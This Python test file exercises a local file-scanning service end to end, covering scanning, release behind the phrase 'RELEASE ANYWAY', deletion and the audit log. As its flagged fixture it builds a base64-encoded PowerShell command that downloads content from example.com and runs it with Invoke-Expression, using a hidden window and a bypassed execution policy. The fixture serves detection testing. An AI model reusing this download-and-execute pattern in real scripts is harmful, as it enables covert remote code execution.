"""End-to-end FastAPI TestClient flow for Milestone 7 local service."""

from __future__ import annotations

import base64
import json
from pathlib import Path

from fastapi.testclient import TestClient

from descrypt.service.config import ServiceConfig
from descrypt.service.main import create_app


def test_end_to_end_scan_release_delete_and_audit_flow(tmp_path: Path) -> None:
    cfg = ServiceConfig(data_dir=tmp_path)
    app = create_app(cfg)
    token = cfg.token_path.read_text(encoding="utf-8").strip()
    headers = {"Authorization": f"Bearer {token}"}

    # Hand-built harmless Hard sample with inert download+exec keywords -> FLAGGED
    inner_ps = (
        "# Harmless inert pattern demo\n"
        "$u = 'http://example.com/update'\n"
        "$r = Invoke-WebRequest -Uri $u\n"
        "Invoke-Expression $r.Content\n"
        "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden\n"
    )
    b64_ps = base64.b64encode(inner_ps.encode("utf-16le")).decode("ascii")
    flagged_sample = f'powershell.exe -NoProfile -EncodedCommand "{b64_ps}"'.encode("utf-8")

    # Also test an M2 dataset Hard sample + benign + decoy
    dev_manifest = json.loads(Path("dataset/ground_truth.json").read_text(encoding="utf-8"))
    hard_entry = next(s for s in dev_manifest["samples"] if s["difficulty"] == "hard")
    benign_entry = next(s for s in dev_manifest["samples"] if s["label"] == "benign")
    decoy_entry = next(s for s in dev_manifest["samples"] if s["label"] == "benign_decoy")

    hard_bytes = (Path("dataset") / hard_entry["file_path"]).read_bytes()
    benign_bytes = (Path("dataset") / benign_entry["file_path"]).read_bytes()
    decoy_bytes = (Path("dataset") / decoy_entry["file_path"]).read_bytes()
    bin_bytes = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\xff\xfe\x00\x01"

    with TestClient(app, base_url="http://127.0.0.1:8765") as client:
        # 1. Scan FLAGGED sample -> FLAGGED, defanged URLs only
        r_flag = client.post(
            "/v1/scan",
            headers=headers,
            files={"file": ("update_check.ps1", flagged_sample, "text/plain")},
            data={"source_url": "http://example.com/update_check.ps1"},
        )
        assert r_flag.status_code == 200
        body_flag = r_flag.json()
        assert body_flag["verdict"] == "FLAGGED"
        assert len(body_flag["reasons"]) >= 1
        serialized_flag = json.dumps(body_flag)
        assert "http://" not in serialized_flag
        assert "hxxp://example[.]com" in serialized_flag

        # 2. Scan M2 Hard sample -> FLAGGED or SUSPICIOUS
        r_hard = client.post(
            "/v1/scan",
            headers=headers,
            files={"file": (Path(hard_entry["file_path"]).name, hard_bytes, "text/plain")},
        )
        assert r_hard.status_code == 200
        assert r_hard.json()["verdict"] in {"FLAGGED", "SUSPICIOUS"}

        # 3. Scan benign & decoy & binary
        r_ben = client.post(
            "/v1/scan",
            headers=headers,
            files={"file": ("clean.js", benign_bytes, "text/plain")},
        )
        assert r_ben.status_code == 200
        assert r_ben.json()["verdict"] == "SAFE"
        ben_id = r_ben.json()["item_id"]

        r_dec = client.post(
            "/v1/scan",
            headers=headers,
            files={"file": ("decoy.js", decoy_bytes, "text/plain")},
        )
        assert r_dec.status_code == 200
        assert r_dec.json()["verdict"] != "FLAGGED"

        r_bin = client.post(
            "/v1/scan",
            headers=headers,
            files={"file": ("image.png", bin_bytes, "image/png")},
        )
        assert r_bin.status_code == 200
        assert r_bin.json()["verdict"] == "COULD_NOT_SCAN"

        # 4. Release FLAGGED item without phrase -> 400; with "RELEASE ANYWAY" -> 200
        flag_id = body_flag["item_id"]
        r_rel_fail = client.post(
            f"/v1/items/{flag_id}/release",
            headers=headers,
            json={"confirm": True, "confirm_phrase": "wrong"},
        )
        assert r_rel_fail.status_code == 400

        r_rel_ok = client.post(
            f"/v1/items/{flag_id}/release",
            headers=headers,
            json={"confirm_phrase": "RELEASE ANYWAY"},
        )
        assert r_rel_ok.status_code == 200
        assert r_rel_ok.content == flagged_sample
        assert r_rel_ok.headers["x-content-type-options"] == "nosniff"
        assert "attachment;" in r_rel_ok.headers["content-disposition"]

        # Release SAFE item with confirm=True
        r_ben_rel = client.post(
            f"/v1/items/{ben_id}/release",
            headers=headers,
            json={"confirm": True},
        )
        assert r_ben_rel.status_code == 200

        # 5. Delete & verify 410 on release after deletion
        r_del = client.delete(f"/v1/items/{flag_id}", headers=headers)
        assert r_del.status_code == 200
        assert client.post(
            f"/v1/items/{flag_id}/release",
            headers=headers,
            json={"confirm_phrase": "RELEASE ANYWAY"},
        ).status_code == 410

        # 6. Verify items listing, report endpoint, and ordered audit trail
        assert client.get("/v1/items", headers=headers).json()["total"] == 5
        assert client.get(f"/v1/items/{ben_id}/report", headers=headers).status_code == 200

        audit = client.get("/v1/audit?limit=50", headers=headers).json()["entries"]
        actions = [e["action"] for e in reversed(audit)]
        assert "RECEIVE" in actions
        assert "SCAN" in actions
        assert "RELEASE" in actions
        assert "DELETE" in actions
        assert actions.index("RECEIVE") < actions.index("SCAN") < actions.index("RELEASE") < actions.index("DELETE")
